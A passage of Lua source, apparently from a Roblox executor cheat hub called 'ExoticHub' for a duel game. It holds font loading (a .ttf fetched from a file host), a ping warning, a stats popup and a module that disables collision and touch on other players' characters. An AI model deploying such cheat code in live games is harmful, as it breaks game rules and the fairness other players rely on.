    return { key = "Starborn", label = "Starborn", font = _G.ExoticFonts.starborn }
  end
  if key == "Starborn" then
    local best
    for _, e in ipairs(_G.ExoticFonts.list()) do
      if e.label and string.find(string.lower(e.label), "starborn", 1, true) then
        if not best then best = e end
        if string.find(e.key, "|Regular|n", 1, true) then best = e break end
      end
    end
    return best
  end
  for _, e in ipairs(_G.ExoticFonts.list()) do
    if e.key == key then return e end
  end
  return nil
end
function _G.ExoticFonts.roots()
  local list = {}
  local core = game:GetService("CoreGui")
  local pg = Player.PlayerGui
  local pgBillboard = pg:FindFirstChild("GreenDuelsBB")
  if pgBillboard then list[#list + 1] = pgBillboard end
  for _, container in ipairs({core, pg}) do
    pcall(function()
      local sg = container:FindFirstChild("ExoticHub")
      if sg then list[#list + 1] = sg end
    end)
  end
  local char = Player.Character
  local head = char and char:FindFirstChild("Head")
  if head then
    for _, n in ipairs({"Green22sBB", "22sSpeedBill", "ExoticHubOverhead", "22sHubOverhead"}) do
      local oh = head:FindFirstChild(n)
      if oh then list[#list + 1] = oh end
    end
  end
  return list
end
function _G.ExoticFonts.isGlyph(obj)
  local t = obj.Text
  if t == nil then return false end
  if string.match(t, "%w") then return false end
  local ok, n = pcall(function() return utf8.len(t) end)
  return ok and n ~= nil and n <= 1
end
function _G.ExoticFonts.applyOne(obj, font)
  if not (obj:IsA("TextLabel") or obj:IsA("TextButton") or obj:IsA("TextBox")) then
    return
  end
  if obj:GetAttribute("ExoticFontLock") then return end
  local F = _G.ExoticFonts
  if F.orig[obj] == nil then
    F.orig[obj] = obj.FontFace
    F.size[obj] = obj.TextSize
  end
  if F.isGlyph(obj) then font = nil end   -- i simboli restano l'originale
  pcall(function()
    obj.FontFace = font or F.orig[obj]
    if F.size[obj] then obj.TextSize = F.size[obj] end
  end)
end
_G.ExoticFonts.MIN_SIZE = 7    -- sotto e' illeggibile
_G.ExoticFonts.MARGIN   = 8    -- respiro ai lati, in pixel
_G.ExoticFonts.MAX_GROW = 1.35 -- quanto al massimo puo' crescere
_G.ExoticFonts.tconns = _G.ExoticFonts.tconns
  or setmetatable({}, {__mode = "k"})
_G.ExoticFonts.lastLen = _G.ExoticFonts.lastLen
  or setmetatable({}, {__mode = "k"})
function _G.ExoticFonts.params()
  local F = _G.ExoticFonts
  if F.gtbp == nil then
    local ok, p = pcall(function() return Instance.new("GetTextBoundsParams") end)
    F.gtbp = (ok and p) or false
  end
  return F.gtbp or nil
end
_G.ExoticFonts.m = _G.ExoticFonts.m or setmetatable({}, {__mode = "k"})
_G.ExoticFonts.aconns = _G.ExoticFonts.aconns
  or setmetatable({}, {__mode = "k"})
_G.ExoticFonts.stamp = _G.ExoticFonts.stamp or 0
function _G.ExoticFonts.reclamp(obj)
  local F = _G.ExoticFonts
  local c = F.m[obj]
  if not c then return end
  if F.isGlyph(obj) then
    if obj.TextSize ~= c.base then obj.TextSize = c.base end
    return
  end
  local s = c.s0
  local box = obj.AbsoluteSize
  if box.X > 1 and box.Y > 1 then
    local auto = obj.AutomaticSize
    local freeX = (auto == Enum.AutomaticSize.X or auto == Enum.AutomaticSize.XY)
    local freeY = (auto == Enum.AutomaticSize.Y or auto == Enum.AutomaticSize.XY)
    if not freeY then
      s = math.min(s, math.max(box.Y - 2, 1) / c.by)
    end
    if not (freeX or c.wrapped) then
      s = math.min(s, math.max(box.X - math.min(F.MARGIN, box.X * 0.08), 1) / c.bx)
    end
  end
  local want = math.floor(c.base * s + 0.5)
  if want < F.MIN_SIZE then want = F.MIN_SIZE end
  if obj.TextSize ~= want then obj.TextSize = want end
end
function _G.ExoticFonts.measure(obj)
  local F = _G.ExoticFonts
  local font = F.current()
  if not font then return false end
  local prm = F.params()
  if not prm then return false end
  F.tsvc = F.tsvc or game:GetService("TextService")
  local base = F.size[obj]
  if not base then base = obj.TextSize; F.size[obj] = base end
  local txt = obj.Text
  if txt == nil or txt == "" then
    F.m[obj] = {base = base, bx = 1, by = 1, s0 = 1, stamp = F.stamp, text = txt}
    return true
  end
  local wrapped = obj.TextWrapped and obj.AbsoluteSize.X > 1
  prm.Text = txt
  prm.Size = base
  prm.Width = wrapped and obj.AbsoluteSize.X or 0
  prm.Font = font
  local ok, b = pcall(function() return F.tsvc:GetTextBoundsAsync(prm) end)
  if not (ok and b and b.X > 0 and b.Y > 0) then return false end
  local s0 = 1
  local of = F.orig[obj]
  if of then
    prm.Font = of
    local ok2, b2 = pcall(function() return F.tsvc:GetTextBoundsAsync(prm) end)
    if ok2 and b2 and b2.X > 0 and b2.Y > 0 then
      s0 = wrapped and (b2.Y / b.Y) or (b2.X / b.X)
    end
  end
  if s0 > F.MAX_GROW then s0 = F.MAX_GROW end
  F.m[obj] = {base = base, bx = b.X, by = b.Y, s0 = s0,
              wrapped = wrapped, stamp = F.stamp, text = txt}
  return true
end
function _G.ExoticFonts.fitOne(obj)
  local F = _G.ExoticFonts
  if not F.current() then return end
  if obj:GetAttribute("ExoticFontLock") then return end
  if not (obj:IsA("TextLabel") or obj:IsA("TextButton") or obj:IsA("TextBox")) then return end
  if obj.TextScaled then return end
  if F.isGlyph(obj) then return true end
  local c = F.m[obj]
  if not (c and c.stamp == F.stamp and c.text == obj.Text) then
    if not F.measure(obj) then return false end
  end
  F.reclamp(obj)
  return true
end
function _G.ExoticFonts.watch(obj)
  local F = _G.ExoticFonts
  if F.aconns[obj] then return end
  F.aconns[obj] = obj:GetPropertyChangedSignal("AbsoluteSize"):Connect(function()
    local G = _G.ExoticFonts
    if not G.current() then return end
    if G.m[obj] then G.reclamp(obj) else pcall(G.fitOne, obj) end
  end)
  if F.tconns[obj] then return end
  F.tconns[obj] = obj:GetPropertyChangedSignal("Text"):Connect(function()
    local G = _G.ExoticFonts
    if not G.current() then return end
    if G.lastLen[obj] == #obj.Text then return end
    G.lastLen[obj] = #obj.Text
    pcall(G.applyOne, obj, G.current())
    pcall(G.fitOne, obj)
  end)
end
function _G.ExoticFonts.fit(pass)
  local F = _G.ExoticFonts
  F.fitToken = (F.fitToken or 0) + 1
  local myToken = F.fitToken
  if not F.current() then return end   -- Default: nessuna modifica
  F.tsvc = F.tsvc or game:GetService("TextService")
  task.spawn(function()
    local list = {}
    for _, root in ipairs(F.roots()) do
      for _, d in ipairs(root:GetDescendants()) do
        if (d:IsA("TextLabel") or d:IsA("TextButton") or d:IsA("TextBox"))
           and not d.TextScaled and not d:GetAttribute("ExoticFontLock") then
          list[#list + 1] = d
        end
      end
    end
    for _, o in ipairs(list) do
      if F.fitToken ~= myToken then return end   -- font cambiato nel frattempo
      if o.Parent then
        F.fitOne(o)
        F.lastLen[o] = #o.Text
        F.watch(o)
      end
    end
    pass = (tonumber(pass) or 0) + 1
    if pass < 3 then
      task.delay(pass == 1 and 0.35 or 1.5, function()
        if F.fitToken ~= myToken then return end
        F.stamp = F.stamp + 1
        F.fit(pass)
      end)
    end
  end)
end
function _G.ExoticFonts.current()
  if toggleStates["Custom Font"] ~= true then return nil end
  local key = _G.ExoticFontChoice
  if not key or key == "Default" then return nil end
  local e = _G.ExoticFonts.byKey(key)
  return e and e.font or nil
end
function _G.ExoticFonts.applyAll()
  local F = _G.ExoticFonts
  local font = F.current()
  for _, root in ipairs(F.roots()) do
    F.applyOne(root, font)
    for _, d in ipairs(root:GetDescendants()) do
      F.applyOne(d, font)
    end
  end
  F.fit()
end
function _G.ExoticFonts.hook()
  local F = _G.ExoticFonts
  for _, c in ipairs(F.conns) do pcall(function() c:Disconnect() end) end
  F.conns = {}
  for _, root in ipairs(F.roots()) do
    F.conns[#F.conns + 1] = root.DescendantAdded:Connect(function(d)
      if not F.current() then return end
      F.applyOne(d, F.current())
      pcall(F.fitOne, d)
      pcall(F.watch, d)
    end)
  end
end
function _G.ExoticFonts.set(key, skipSave)
  _G.ExoticFontChoice = key or "Default"
  _G.ExoticFonts.stamp = (_G.ExoticFonts.stamp or 0) + 1
  _G.ExoticFonts.applyAll()
  _G.ExoticFonts.hook()
  pcall(function()
    if type(_G.__refreshSpeedBillboards) == "function" then
      local F = _G.ExoticFonts
      local font = F.current and F.current() or nil
      for _, p in ipairs(game:GetService("Players"):GetPlayers()) do
        local char = p.Character
        local head = char and char:FindFirstChild("Head")
        if head then
          for _, n in ipairs({"Green22sBB", "GreenDuelsBB", "22sSpeedBill"}) do
            local bb = head:FindFirstChild(n)
            if bb then
              for _, child in ipairs(bb:GetChildren()) do
                if child:IsA("TextLabel") then
                  F.applyOne(child, font)
                end
              end
            end
          end
        end
      end
    end
  end)
  if not skipSave and saveConfig then pcall(saveConfig) end
end
task.spawn(function() pcall(_G.ExoticFonts.list) end)
task.spawn(function()
  local F = _G.ExoticFonts
  local okLoad = pcall(function()
    if not isfile("starborn.ttf") then
      local okGet, data = pcall(game.HttpGet, game, "https://files.catbox.moe/pwgdui.ttf")
      if not okGet or not data or #data < 1000 then error("starborn download failed") end
      writefile("starborn.ttf", data)
    end
    if not isfile("starborn.json") then
      writefile("starborn.json", game:GetService("HttpService"):JSONEncode({
        name = "Starborn",
        faces = {{
          name    = "Regular",
          weight  = 400,
          style   = "normal",
          assetId = getcustomasset("starborn.ttf"),
        }}
      }))
    end
    F.starborn = Font.new(getcustomasset("starborn.json"))
  end)
  if not okLoad or not F.starborn then return end
  F.cache = nil          -- rebuild the catalogue so Starborn is listed first
  pcall(F.list)
  if not _G.ExoticFontChoice or _G.ExoticFontChoice == "" then _G.ExoticFontChoice = "Starborn" end
  for _, delaySec in ipairs({ 0.5, 3, 8 }) do
    task.wait(delaySec)
    if toggleStates["Custom Font"] == true and _G.ExoticFontChoice == "Starborn" then
      pcall(F.set, "Starborn", true)
    end
  end
end)
if not _G.ExoticFonts.charConn then
  _G.ExoticFonts.charConn = Player.CharacterAdded:Connect(function()
    task.delay(1.5, function()
      if not _G.ExoticFonts.current() then return end
      pcall(_G.ExoticFonts.applyAll)
      pcall(_G.ExoticFonts.hook)
    end)
  end)
end
	end
	ScreenGui.Enabled = true
	task.defer(function()
	for _, feature in ipairs({ "FPS Boost", "Anti Lag", "Potato Graphics", "Vivid Graphics", "Saturated Colors" }) do
	if toggleStates[feature] and FeaturePostToggle[feature] then
	pcall(function() FeaturePostToggle[feature](true) end)
	end
	end
	end)
	end
	end)()
do
	local Players = game:GetService("Players")
	local LP = Players.LocalPlayer
	local NPC = { parts = {}, charConns = {}, connections = {}, running = false }
	local function lockPart(part, killTouch)
		if not part or not part:IsA("BasePart") then return end
		if NPC.parts[part] then return end
		local e = { cc = part.CanCollide, ct = part.CanTouch }
		NPC.parts[part] = e
		pcall(function() part.CanCollide = false end)
		if killTouch then pcall(function() part.CanTouch = false end) end
		e.conn = part:GetPropertyChangedSignal("CanCollide"):Connect(function()
			if not NPC.running then return end
			if part.CanCollide then pcall(function() part.CanCollide = false end) end
		end)
		e.destroy = part.AncestryChanged:Connect(function()
			if part:IsDescendantOf(game) then return end
			if e.conn then pcall(function() e.conn:Disconnect() end) end
			if e.destroy then pcall(function() e.destroy:Disconnect() end) end
			NPC.parts[part] = nil
		end)
	end
	local function unlockPart(part)
		local e = NPC.parts[part]
		if not e then return end
		if e.conn then pcall(function() e.conn:Disconnect() end) end
		if e.destroy then pcall(function() e.destroy:Disconnect() end) end
		NPC.parts[part] = nil
		if part and part.Parent then
			pcall(function() part.CanCollide = e.cc end)
			pcall(function() part.CanTouch = e.ct end)
		end
	end
	local function hookCharacter(char, isSelf)
		if not char or NPC.charConns[char] then return end
		NPC.charConns[char] = {}
		local function handle(obj)
			if not NPC.running then return end
			if not obj:IsA("BasePart") then return end
			if isSelf and obj.Name == "HumanoidRootPart" then return end
			lockPart(obj, not isSelf)
		end
		for _, obj in ipairs(char:GetDescendants()) do handle(obj) end
		table.insert(NPC.charConns[char], char.DescendantAdded:Connect(handle))
		table.insert(NPC.charConns[char], char.AncestryChanged:Connect(function(_, parent)
			if parent == nil then
				for _, c in ipairs(NPC.charConns[char] or {}) do pcall(function() c:Disconnect() end) end
				NPC.charConns[char] = nil
			end
		end))
	end
	local function startCore()
		if NPC.running then return end
		NPC.running = true
		for _, c in ipairs(NPC.connections) do pcall(function() c:Disconnect() end) end
		NPC.connections = {}
		for _, plr in ipairs(Players:GetPlayers()) do
			if plr.Character then hookCharacter(plr.Character, plr == LP) end
			table.insert(NPC.connections, plr.CharacterAdded:Connect(function(ch)
				task.wait(0.1)
				if NPC.running then hookCharacter(ch, plr == LP) end
			end))
		end
		table.insert(NPC.connections, Players.PlayerAdded:Connect(function(plr)
			table.insert(NPC.connections, plr.CharacterAdded:Connect(function(ch)
				task.wait(0.1)
				if NPC.running then hookCharacter(ch, false) end
			end))
		end))
	end
	local function stopCore()
		NPC.running = false
		for _, c in ipairs(NPC.connections) do pcall(function() c:Disconnect() end) end
		NPC.connections = {}
		for char, list in pairs(NPC.charConns) do
			for _, c in ipairs(list) do pcall(function() c:Disconnect() end) end
			NPC.charConns[char] = nil
		end
		for part in pairs(NPC.parts) do unlockPart(part) end
		NPC.parts = {}
	end
	_G.__ExoticNoPlayerCollision = {
		SetEnabled = function(on)
			if on then startCore() else stopCore() end
		end,
	}
	task.defer(function()
		local on = false
		pcall(function()
			if type(toggleStates) == "table" and toggleStates["No Player Collision"] == true then on = true end
		end)
		if not on then
			pcall(function()
				local data = readfile and readfile("ExoticHub_UI_Config.txt")
				if type(data) == "string" and data:find("T:No Player Collision=true", 1, true) then on = true end
			end)
		end
		if on then _G.__ExoticNoPlayerCollision.SetEnabled(true) end
	end)
end
do
	local hidePingWarner = false
	local RunService = game:GetService("RunService")
	local Players = game:GetService("Players")
	local Stats = game:GetService("Stats")
	local LP = Players.LocalPlayer
	local parent
	parent = LP:WaitForChild("PlayerGui")
	pcall(function()
		local old = parent:FindFirstChild("VestPingWarner")
		if old then old:Destroy() end
	end)
	local gui = Instance.new("ScreenGui")
	gui.Name = "VestPingWarner"
	gui.ResetOnSpawn = false
	gui.IgnoreGuiInset = true
	gui.DisplayOrder = 90
	gui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
	gui.Parent = parent
	local warnFrame = Instance.new("Frame")
	warnFrame.Name = "PingWarner"
	warnFrame.Size = UDim2.new(0, 280, 0, 48)
	warnFrame.Position = UDim2.new(0.5, -140, 0, 58)
	warnFrame.BackgroundColor3 = Color3.fromRGB(120, 10, 10)
	warnFrame.BackgroundTransparency = 0.06
	warnFrame.BorderSizePixel = 0
	warnFrame.Visible = false
	warnFrame.ZIndex = 25
	warnFrame.Parent = gui
	Instance.new("UICorner", warnFrame).CornerRadius = UDim.new(0, 10)
	local stroke = Instance.new("UIStroke", warnFrame)
	stroke.Color = Color3.fromRGB(200, 50, 50)
	stroke.Thickness = 1.5
	local icon = Instance.new("TextLabel", warnFrame)
	icon.Size = UDim2.new(0, 28, 1, 0)
	icon.Position = UDim2.fromOffset(8, 0)
	icon.BackgroundTransparency = 1
	icon.Text = "⚠"
	icon.TextColor3 = Color3.fromRGB(255, 200, 50)
	icon.Font = Enum.Font.FredokaOne
	icon.TextSize = 20
	icon.ZIndex = 26
	local title = Instance.new("TextLabel", warnFrame)
	title.Size = UDim2.new(1, -44, 0, 22)
	title.Position = UDim2.fromOffset(38, 4)
	title.BackgroundTransparency = 1
	title.Text = "HIGH PING - DON'T DUEL"
	title.TextColor3 = Color3.fromRGB(255, 255, 255)
	title.Font = Enum.Font.FredokaOne
	title.TextSize = 12
	title.TextXAlignment = Enum.TextXAlignment.Left
	title.ZIndex = 26
	local sub = Instance.new("TextLabel", warnFrame)
	sub.Size = UDim2.new(1, -44, 0, 16)
	sub.Position = UDim2.fromOffset(38, 26)
	sub.BackgroundTransparency = 1
	sub.Text = "0 ms (over 120ms)"
	sub.TextColor3 = Color3.fromRGB(220, 180, 180)
	sub.Font = Enum.Font.FredokaOne
	sub.TextSize = 10
	sub.TextXAlignment = Enum.TextXAlignment.Left
	sub.ZIndex = 26
	local function isEnabled()
		if toggleStates and toggleStates["High Ping Warning"] == false then return false end
		return true
	end
	task.spawn(function()
		while gui and gui.Parent do
			pcall(function()
				local ping = 0
				pcall(function()
					ping = math.floor(Stats.Network.ServerStatsItem["Data Ping"]:GetValue() + 0.5)
				end)
				if ping > 120 and isEnabled() then
					sub.Text = tostring(ping) .. " ms (over 120ms)"
					warnFrame.Visible = true
				else
					warnFrame.Visible = false
				end
			end)
			task.wait(0.5)
		end
	end)
	FeaturePostToggle = FeaturePostToggle or {}
	FeaturePostToggle["Auto Hit After Drop"] = function(active)
		active = active == true
		if toggleStates then toggleStates["Auto Hit After Drop"] = active end
	end
	FeaturePostToggle["High Ping Warning"] = function(active)
		active = active == true
		if toggleStates then toggleStates["High Ping Warning"] = active end
		if not active then warnFrame.Visible = false end
	end
	_G.__ExoticHighPingWarning = {
		SetEnabled = function(on)
			if FeaturePostToggle["High Ping Warning"] then FeaturePostToggle["High Ping Warning"](on == true) end
		end,
		IsEnabled = isEnabled,
	}
end
task.spawn(function()
	pcall(function()
		local Players = game:GetService("Players")
		local RunService = game:GetService("RunService")
		local Stats = game:GetService("Stats")
		local lp = Players.LocalPlayer
		if not lp then return end
		local parent
		parent = lp:WaitForChild("PlayerGui")
		pcall(function()
			local old = parent:FindFirstChild("ExoticTopBanner")
			if old then old:Destroy() end
		end)
		local accentOf = function()
			local ok, c = pcall(function() return _G.__ExoticAccentColor and _G.__ExoticAccentColor() end)
			if ok and typeof(c) == "Color3" then return c end
			return Color3.fromRGB(255, 255, 255)
		end
		local gui = Instance.new("ScreenGui")
		gui.Name = "ExoticTopBanner"
		gui.ResetOnSpawn = false
		gui.IgnoreGuiInset = true
		gui.DisplayOrder = 50
		gui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
		gui.Parent = parent
		local bar = Instance.new("Frame")
		bar.Name = "Banner"
		bar.AnchorPoint = Vector2.new(0.5, 0)
		bar.Position = UDim2.new(0.5, 0, 0, 6)
		bar.Size = UDim2.fromOffset(190, 50)
		bar.BackgroundColor3 = Color3.fromRGB(12, 14, 22)
		bar.BackgroundTransparency = 0.05
		bar.BorderSizePixel = 0
		bar.Parent = gui
		Instance.new("UICorner", bar).CornerRadius = UDim.new(0, 14)
		local st = Instance.new("UIStroke", bar)
		st.Thickness = 1.2
		st.Transparency = 0.35
		st.Color = accentOf()
		local logo = Instance.new("ImageLabel")
		logo.Size = UDim2.fromOffset(36, 36)
		logo.Position = UDim2.fromOffset(8, 7)
		logo.BackgroundColor3 = Color3.fromRGB(30, 30, 34)
		logo.BorderSizePixel = 0
		logo.Parent = bar
		Instance.new("UICorner", logo).CornerRadius = UDim.new(1, 0)
		local ls = Instance.new("UIStroke", logo)
		ls.Thickness = 1.5
		ls.Color = st.Color
		task.spawn(function()
			pcall(function()
				logo.Image = Players:GetUserThumbnailAsync(lp.UserId, Enum.ThumbnailType.HeadShot, Enum.ThumbnailSize.Size100x100)
			end)
		end)
		local function label(text, size, color, font, y, h)
			local l = Instance.new("TextLabel")
			l.BackgroundTransparency = 1
			l.Position = UDim2.fromOffset(52, y)
			l.Size = UDim2.new(1, -58, 0, h)
			l.Font = font
			l.TextSize = size
			l.TextColor3 = color
			l.TextXAlignment = Enum.TextXAlignment.Left
			l.Text = text
			l.Parent = bar
			return l
		end
		label("WE LOVE VYSE DUELS", 12, Color3.fromRGB(255, 255, 255), Enum.Font.GothamBlack, 4, 16)
		local disc = label("discord.gg/vysehubb", 10, Color3.fromRGB(190, 190, 200), Enum.Font.Gotham, 20, 26)
		local statsL = label("60 FPS  ·  0 ms", 10, Color3.fromRGB(255, 255, 255), Enum.Font.FredokaOne, 33, 12)
		local frames, acc = 0, 0
		local conn
		conn = RunService.RenderStepped:Connect(function(dt)
			if not gui.Parent then conn:Disconnect() return end
			frames += 1
			acc += dt
			if acc >= 0.5 then
				local fps = math.floor(frames / acc + 0.5)
				frames, acc = 0, 0
				local ping = 0
				pcall(function()
					ping = math.floor(Stats.Network.ServerStatsItem["Data Ping"]:GetValue() + 0.5)
				end)
				statsL.Text = fps .. " FPS  ·  " .. ping .. " ms"
				st.Color = accentOf()
				ls.Color = st.Color
			end
		end)
	end)
end)
task.spawn(function()
	local okStats, errStats = pcall(function()
		local Players = game:GetService("Players")
		local lp = Players.LocalPlayer
		if not lp then return end
		local parent
		parent = lp:WaitForChild("PlayerGui")
		pcall(function()
			local old = parent:FindFirstChild("ExoticStatsGui")
			if old then old:Destroy() end
		end)
		local accentOf = function()
			local ok, c = pcall(function() return _G.__ExoticAccentColor and _G.__ExoticAccentColor() end)
			if ok and typeof(c) == "Color3" then return c end
			return Color3.fromRGB(139, 92, 246)
		end
		local HttpService = game:GetService("HttpService")
		local FILE = "ExoticDuelStats.json"
		local wins, losses, lastDueled = 0, 0, "—"
		pcall(function()
			if isfile and readfile and isfile(FILE) then
				local data = HttpService:JSONDecode(readfile(FILE))
				wins = math.max(0, math.floor(tonumber(data.wins) or 0))
				losses = math.max(0, math.floor(tonumber(data.losses) or 0))
				if type(data.last) == "string" and data.last ~= "" then lastDueled = data.last end
			end
		end)
		local function saveStats()
			pcall(function()
				if writefile then
					writefile(FILE, HttpService:JSONEncode({ wins = wins, losses = losses, last = lastDueled }))
				end
			end)
		end
		local gui = Instance.new("ScreenGui")
		gui.Name = "ExoticStatsGui"
		gui.ResetOnSpawn = false
		gui.IgnoreGuiInset = true
		gui.DisplayOrder = 2000 -- above the hub panels so the popup is never hidden behind them
		gui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
		gui.Parent = parent
		local function mk(class, props, par)
			local o = Instance.new(class)
			for k, v in pairs(props) do o[k] = v end
			o.Parent = par
			return o
		end
		local btn = mk("TextButton", {
			Name = "StatsButton", AnchorPoint = Vector2.new(0.5, 0), Position = UDim2.new(0.5, 0, 0, 60),
			Size = UDim2.fromOffset(110, 28), BackgroundColor3 = Color3.fromRGB(8, 10, 18),
			BackgroundTransparency = 0.08, BorderSizePixel = 0, AutoButtonColor = false, Text = "STATS",
			TextColor3 = Color3.fromRGB(255, 255, 255), Font = Enum.Font.FredokaOne, TextSize = 13,
		}, gui)
		Instance.new("UICorner", btn).CornerRadius = UDim.new(0, 6)
		local btnStroke = mk("UIStroke", { Thickness = 1.2, Transparency = 0.35, Color = accentOf() }, btn)
		local popup = mk("Frame", {
			Name = "StatsPopup", AnchorPoint = Vector2.new(0.5, 0), Position = UDim2.new(0.5, 0, 0, 96),
			Size = UDim2.fromOffset(260, 300), BackgroundColor3 = Color3.fromRGB(14, 15, 18),
			BackgroundTransparency = 0.03, BorderSizePixel = 0, Visible = false, Active = true, ZIndex = 10,
		}, gui)
		Instance.new("UICorner", popup).CornerRadius = UDim.new(0, 10)
		mk("UIStroke", { Thickness = 1.5, Transparency = 0.1, Color = Color3.fromRGB(235, 235, 240) }, popup)
		mk("TextLabel", {
			BackgroundTransparency = 1, Position = UDim2.fromOffset(16, 12), Size = UDim2.new(1, -60, 0, 24),
			Font = Enum.Font.FredokaOne, Text = "STATS / ANALYTICS", TextSize = 15,
			TextColor3 = Color3.fromRGB(255, 255, 255), TextXAlignment = Enum.TextXAlignment.Left, ZIndex = 11,
		}, popup)
		local closeBtn = mk("TextButton", {
			AnchorPoint = Vector2.new(1, 0), Position = UDim2.new(1, -10, 0, 10), Size = UDim2.fromOffset(28, 28),
			BackgroundColor3 = Color3.fromRGB(8, 10, 18), BackgroundTransparency = 0.05, BorderSizePixel = 0, AutoButtonColor = false,
			Font = Enum.Font.FredokaOne, Text = "X", TextSize = 14, TextColor3 = Color3.fromRGB(255, 255, 255), ZIndex = 11,
		}, popup)
		Instance.new("UICorner", closeBtn).CornerRadius = UDim.new(0, 6)
		local function card(y, caption, valueColor, size)
			local row = mk("Frame", {
				Position = UDim2.fromOffset(12, y), Size = UDim2.new(1, -24, 0, 62),
				BackgroundColor3 = Color3.fromRGB(22, 24, 28), BorderSizePixel = 0, ZIndex = 11,
			}, popup)
			Instance.new("UICorner", row).CornerRadius = UDim.new(0, 6)
			mk("TextLabel", {
				BackgroundTransparency = 1, Position = UDim2.fromOffset(14, 8), Size = UDim2.new(1, -28, 0, 16),
				Font = Enum.Font.FredokaOne, Text = caption, TextSize = 12, TextColor3 = Color3.fromRGB(225, 225, 230),
				TextXAlignment = Enum.TextXAlignment.Left, ZIndex = 12,
			}, row)
			return mk("TextLabel", {
				BackgroundTransparency = 1, Position = UDim2.fromOffset(14, 26), Size = UDim2.new(1, -28, 0, 30),
				Font = Enum.Font.FredokaOne, Text = "0", TextSize = size or 26, TextColor3 = valueColor,
				TextXAlignment = Enum.TextXAlignment.Left, TextTruncate = Enum.TextTruncate.AtEnd, ZIndex = 12,
			}, row)
		end
		local winsVal = card(46, "WINS", Color3.fromRGB(80, 220, 140))
		local lossVal = card(114, "LOSSES", Color3.fromRGB(245, 95, 95))
		local lastVal = card(182, "LAST DUELED", Color3.fromRGB(255, 255, 255), 20)
		local rateLbl = mk("TextLabel", {
			BackgroundTransparency = 1, Position = UDim2.fromOffset(16, 258), Size = UDim2.new(1, -100, 0, 28),
			Font = Enum.Font.FredokaOne, Text = "WIN RATE --", TextSize = 12,
			TextColor3 = Color3.fromRGB(235, 235, 240), TextXAlignment = Enum.TextXAlignment.Left, ZIndex = 11,
		}, popup)
		local resetBtn = mk("TextButton", {
			AnchorPoint = Vector2.new(1, 0), Position = UDim2.new(1, -12, 0, 260), Size = UDim2.fromOffset(78, 24),
			BackgroundColor3 = Color3.fromRGB(26, 28, 34), BorderSizePixel = 0, AutoButtonColor = false,
			Font = Enum.Font.FredokaOne, Text = "RESET", TextSize = 11,
			TextColor3 = Color3.fromRGB(235, 235, 240), ZIndex = 11,
		}, popup)
		Instance.new("UICorner", resetBtn).CornerRadius = UDim.new(0, 6)
		local function refresh()
			winsVal.Text = tostring(wins)
			lossVal.Text = tostring(losses)
			lastVal.Text = lastDueled
			local total = wins + losses
			rateLbl.Text = total > 0
				and string.format("WIN RATE %d%%  ·  %d games", math.floor(wins / total * 100 + 0.5), total)
				or "WIN RATE --"
			btnStroke.Color = accentOf()
		end
		refresh()
		local popScale = mk("UIScale", { Scale = 1 }, popup)
		local function setOpen(on)
			if on then
				refresh()
				popScale.Scale = 0.85
				popup.Visible = true
				pcall(function()
					game:GetService("TweenService"):Create(popScale,
						TweenInfo.new(0.16, Enum.EasingStyle.Back, Enum.EasingDirection.Out), { Scale = 1 }):Play()
				end)
			else
				popup.Visible = false
			end
		end
		btn.Activated:Connect(function() setOpen(not popup.Visible) end)
		closeBtn.Activated:Connect(function() setOpen(false) end)
		local confirmReset = false
		resetBtn.Activated:Connect(function()
			if not confirmReset then
				confirmReset = true
				resetBtn.Text = "SURE?"
				task.delay(2.5, function()
					confirmReset = false
					if resetBtn.Parent then resetBtn.Text = "RESET" end
				end)
				return
			end
			confirmReset = false
			wins, losses, lastDueled = 0, 0, "—"
			resetBtn.Text = "RESET"
			saveStats()
			refresh()
		end)
		do
			local UIS = game:GetService("UserInputService")
			local dragging, dragStart, startPos
			popup.InputBegan:Connect(function(input)
				if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
					dragging, dragStart, startPos = true, input.Position, popup.Position
				end
			end)
			UIS.InputChanged:Connect(function(input)
				if dragging and (input.UserInputType == Enum.UserInputType.MouseMovement or input.UserInputType == Enum.UserInputType.Touch) then
					local d = input.Position - dragStart
					popup.Position = UDim2.new(startPos.X.Scale, startPos.X.Offset + d.X, startPos.Y.Scale, startPos.Y.Offset + d.Y)
				end
			end)
			UIS.InputEnded:Connect(function(input)
				if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
					dragging = false
				end
			end)
		end
		local function nearestOpponent()
			local best, bestDist
			pcall(function()
				local myRoot = lp.Character and lp.Character:FindFirstChild("HumanoidRootPart")
				if not myRoot then return end
				for _, p in ipairs(Players:GetPlayers()) do
					if p ~= lp then
						local r = p.Character and p.Character:FindFirstChild("HumanoidRootPart")
						if r then
							local d = (r.Position - myRoot.Position).Magnitude
							if not bestDist or d < bestDist then best, bestDist = p, d end
						end
					end
				end
			end)
			return best and best.Name or nil
		end
		local lastKey, lastTime = "", 0
		local function handleText(raw)
			if type(raw) ~= "string" or raw == "" then return end
			local text = raw:gsub("<[^>]+>", ""):lower()
			local winner = text:match("@([%w_]+)%s+won%s+the%s+duel")
			if not winner then return end
			local now = os.clock()
			if winner == lastKey and now - lastTime < 3 then return end
			lastKey, lastTime = winner, now
			if winner == lp.Name:lower() or winner == lp.DisplayName:lower() then
				wins += 1
				lastDueled = nearestOpponent() or lastDueled
			else
				losses += 1
				lastDueled = winner
			end
			saveStats()
			refresh()
		end
		local conns = {}
		local function track(c) if c then table.insert(conns, c) end return c end
		pcall(function()
			local TCS = game:GetService("TextChatService")
			track(TCS.MessageReceived:Connect(function(msg) handleText(msg.Text) end))
		end)
		pcall(function()
			local RS = game:GetService("ReplicatedStorage")
			local ev = RS:FindFirstChild("DefaultChatSystemChatEvents")
			local done = ev and ev:FindFirstChild("OnMessageDoneFiltering")
			if done then
				track(done.OnClientEvent:Connect(function(data)
					if type(data) == "table" then handleText(data.Message) end
				end))
			end
		end)
		pcall(function()
			local pg = lp:WaitForChild("PlayerGui", 10)
			if not pg then return end
			local function hook(o)
				if o:IsA("TextLabel") or o:IsA("TextButton") then
					track(o:GetPropertyChangedSignal("Text"):Connect(function() handleText(o.Text) end))
				end
			end
			track(pg.DescendantAdded:Connect(function(o)
				task.defer(function()
					hook(o)
					if (o:IsA("TextLabel") or o:IsA("TextButton")) and o.Visible then handleText(o.Text) end
				end)
			end))
			for _, o in ipairs(pg:GetDescendants()) do hook(o) end
		end)
		task.spawn(function()
			while gui.Parent do
				pcall(function() btnStroke.Color = accentOf() end)
				task.wait(1)
			end
		end)
